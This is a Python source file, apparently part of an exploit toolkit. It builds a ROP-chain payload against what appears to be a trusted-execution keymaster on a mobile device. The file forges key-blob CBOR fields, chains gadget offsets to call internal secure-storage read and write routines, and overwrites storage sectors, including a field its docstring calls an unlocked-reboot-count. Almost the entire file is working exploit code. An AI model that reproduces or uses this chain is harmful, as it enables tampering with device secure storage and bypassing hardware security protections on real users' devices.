import struct
from lq_rop_engine import LqRopBuilder
from lq_stage0_chain import append_exit_to_mink_loop
from km_exp import cbor_uint, cbor_map, cbor_bstr, make_int_arr_cbor
from cborraw import arr_items_raw, map_pairs_raw, bstr_payload, cbor_arr_raw, cbor_map_raw

TOTAL_INB = 0x2800
OBJ_OFF = 0x600
CHAIN_OFF = 0xA00
SECTOR_NEW_OFF = 0x1800
SECTOR_ORIG_OFF = 0x1A00
FRAME_SRC_OFF = 0x1C00
SECTOR_EXTRA_OFF = 0x2000  # up to 4 extra 512B sectors within TOTAL_INB=0x2800
RSP_SZ = 0x4000

MEMCPY_LQ = 0x6C824
SUB_READ_BTMK = 0x1ACBC
SUB_WRITE_BTMK = 0x1AD54

POP_X19_NO_X0 = 0x2C     # ldr x19, [sp, #0x10] ; ldp x29, x30, [sp], #0x20 ; ret
STORE_W0_X19 = 0x5A7DC  # str w0, [x19, #0x168] ; ldp x20, x19, [sp, #0x20] ; ldr x21, [sp, #0x10] ; ldp x29, x30, [sp], #0x30 ; ret


def build_store_cbor_body(kb, obj_va):
    V = obj_va ^ 0x38fd256eca764b19
    C = (0x2f8 - 0x200) // 4
    arrA = make_int_arr_cbor([0] * 6 + [130, C & 0xffffffff, (C >> 32) & 0xffffffff])
    arrB = make_int_arr_cbor([V & 0xffffffff, (V >> 32) & 0xffffffff])
    items = arr_items_raw(kb)
    chars = bstr_payload(items[3])
    cm = map_pairs_raw(chars)
    tee_raw = next(v for k, _, v in cm if k == 1)
    sw_raw = next(v for k, _, v in cm if k == 0)
    tp = []
    for kv, kr, vb in map_pairs_raw(tee_raw):
        if isinstance(kv, int) and kv in (0x20000001, 0x200000CB):
            continue
        if kv == 0x10000002:
            vb = cbor_uint(0x999)
        tp.append((kr, vb))
    tp.append((cbor_uint(0x20000001), arrA))
    tp.append((cbor_uint(0x200000CB), arrB))
    new_chars = cbor_map_raw([(cbor_uint(1), cbor_map_raw(tp)), (cbor_uint(0), sw_raw)])
    items[3] = cbor_bstr(new_chars)
    kb_t = cbor_arr_raw(items)
    return cbor_map([(cbor_uint(0x17), cbor_bstr(kb_t))])


def _append_call_ret_capture(rop, cm_base, fn_va, a0, a1, a2, ret_dst_va, cur_state):
    rop.call(fn_va, a0, a1, a2, cur_state)
    rop.append_raw_item(cm_base + POP_X19_NO_X0, 0x20, 0x8, {0x00: 0, 0x10: ret_dst_va - 0x168})
    cur_state[19] = ret_dst_va - 0x168
    cur_state[29] = 0
    rop.append_raw_item(cm_base + STORE_W0_X19, 0x30, 0x8, {0x00: 0, 0x10: 0, 0x20: 0, 0x28: 0})
    cur_state[19] = 0
    cur_state[20] = 0
    cur_state[21] = 0
    cur_state[29] = 0
    cur_state[0] = None


def build_ovr_inb(mode, kb, P0, P1, srv, km_base, cm_base,
                  S_after, q_leak=None, sector_new=None, sector_orig=None,
                  extra_writes=None, exit_mode='mink'):
    """Compose an OVR0 BTMK request.

    ``extra_writes`` is an optional list of ``(btmk_sector, 512-byte data)``
    pairs written after sector 0 in the same ROP chain (used for the
    panther ``+0x9f8`` unlocked-reboot-count field at BTMK sector 4 offset
    0x1f8). When empty/None the emitted chain is byte-identical to the
    proven single-sector write chain.
    """
    OBJ = P0 + OBJ_OFF
    cbor_body = build_store_cbor_body(kb, OBJ)

    cur_state = {29: 0}
    rop = LqRopBuilder(cm_base)

    if mode == 'read':
        rop.call(cm_base + MEMCPY_LQ, P1 + 0x40, km_base + SUB_READ_BTMK, 16, cur_state)
        rop.call(cm_base + MEMCPY_LQ, P1 + 0x50, km_base + SUB_WRITE_BTMK, 16, cur_state)
        rop.call(cm_base + MEMCPY_LQ, P1 + 0x60, km_base + 0x54bc8, 0x20, cur_state)
        rop.call(cm_base + MEMCPY_LQ, P1 + 0x80, srv, 0x60, cur_state)
        _append_call_ret_capture(rop, cm_base, km_base + SUB_READ_BTMK, 0, P1 + 0x400, 0x2000, P1 + 0x30, cur_state)
    elif mode == 'write':
        assert sector_new is not None and len(sector_new) == 0x200
        assert sector_orig is not None and len(sector_orig) == 0x200
        rop.call(cm_base + MEMCPY_LQ, P1 + 0x40, km_base + SUB_READ_BTMK, 16, cur_state)
        rop.call(cm_base + MEMCPY_LQ, P1 + 0x50, km_base + SUB_WRITE_BTMK, 16, cur_state)
        rop.call(cm_base + MEMCPY_LQ, P1 + 0x60, km_base + 0x54bc8, 0x20, cur_state)
        _append_call_ret_capture(rop, cm_base, km_base + SUB_WRITE_BTMK, 0, P0 + SECTOR_NEW_OFF, 0x200, P1 + 0x30, cur_state)
        for idx, (sector, data) in enumerate(extra_writes or []):
            assert isinstance(sector, int) and 0 <= sector < 0x10
            assert len(data) == 0x200
            buf_off = SECTOR_EXTRA_OFF + idx * 0x200
            assert buf_off + 0x200 <= TOTAL_INB
            # SUB_WRITE_BTMK(a0=byte_offset, x1=src, w2=len) does
            # qsee_stor_write(sector=a0>>9, buf=x1, nsectors=w2>>9).
            _append_call_ret_capture(rop, cm_base, km_base + SUB_WRITE_BTMK,
                                     sector * 0x200, P0 + buf_off, 0x200,
                                     P1 + 0x48 + idx * 8, cur_state)
        _append_call_ret_capture(rop, cm_base, km_base + SUB_READ_BTMK, 0, P1 + 0x400, 0x2000, P1 + 0x38, cur_state)
        rop.call(cm_base + MEMCPY_LQ, P1 + 0x80, srv, 0x60, cur_state)
    else:
        raise ValueError(mode)

    if exit_mode == 'mink':
        assert q_leak is not None
        mink_sp = q_leak['M_x29'] - 0x20
        F_exit, frame_bytes = append_exit_to_mink_loop(
            rop, cm_base, mink_sp, srv, q_leak['x20'], q_leak['x21'], q_leak['x22'], q_leak['M_x29'],
            P0 + FRAME_SRC_OFF, cur_state)
        min_a, chain_bytes = rop.materialize(P0 + CHAIN_OFF, cm_base + 0x40e48)
    elif exit_mode == 'oninvoke':
        F_exit = S_after - 0x60
        rop.call(cm_base + MEMCPY_LQ, F_exit, P0 + FRAME_SRC_OFF, 0x60, cur_state)
        rop.set_regs_tracked({29: F_exit}, cur_state)
        frame_bytes = bytearray(0x60)
        struct.pack_into('<Q', frame_bytes, 0x08, km_base + 0x2f5c)
        struct.pack_into('<Q', frame_bytes, 0x50, 0)
        frame_bytes = bytes(frame_bytes)
        min_a, chain_bytes = rop.materialize(P0 + CHAIN_OFF, cm_base + 0x40e48)
    else:
        raise ValueError(exit_mode)

    chain_end_off = CHAIN_OFF + len(chain_bytes)
    assert min_a == P0 + CHAIN_OFF, (hex(min_a), hex(P0 + CHAIN_OFF))
    assert len(cbor_body) < OBJ_OFF - 4, ('cbor too big', len(cbor_body))
    assert chain_end_off + 0x100 < SECTOR_NEW_OFF, ('chain overlaps staged data', hex(chain_end_off))
    assert SECTOR_NEW_OFF + 0x200 <= SECTOR_ORIG_OFF
    assert SECTOR_ORIG_OFF + 0x200 <= FRAME_SRC_OFF
    assert FRAME_SRC_OFF + 0x60 <= TOTAL_INB

    inb = bytearray(TOTAL_INB)
    struct.pack_into('<I', inb, 0, 0x2109)
    inb[4:4 + len(cbor_body)] = cbor_body

    ob = bytearray(0x400)
    struct.pack_into('<I', ob, 0, 0x43504852)
    struct.pack_into('<Q', ob, 8, OBJ + 0x200)
    struct.pack_into('<Q', ob, 0x48, P0 + CHAIN_OFF)
    struct.pack_into('<Q', ob, 0x98, cm_base + 0x4ba2c)
    struct.pack_into('<Q', ob, 0x200 + 0x40, 0)
    struct.pack_into('<Q', ob, 0x200 + 0x20, cm_base + 0x84918)
    inb[OBJ_OFF:OBJ_OFF + len(ob)] = ob

    if sector_new is not None:
        inb[SECTOR_NEW_OFF:SECTOR_NEW_OFF + 0x200] = sector_new
    if sector_orig is not None:
        inb[SECTOR_ORIG_OFF:SECTOR_ORIG_OFF + 0x200] = sector_orig
    for idx, (sector, data) in enumerate(extra_writes or []):
        buf_off = SECTOR_EXTRA_OFF + idx * 0x200
        inb[buf_off:buf_off + 0x200] = data
    inb[FRAME_SRC_OFF:FRAME_SRC_OFF + 0x60] = frame_bytes
    inb[CHAIN_OFF:chain_end_off] = chain_bytes
    return bytes(inb), chain_end_off
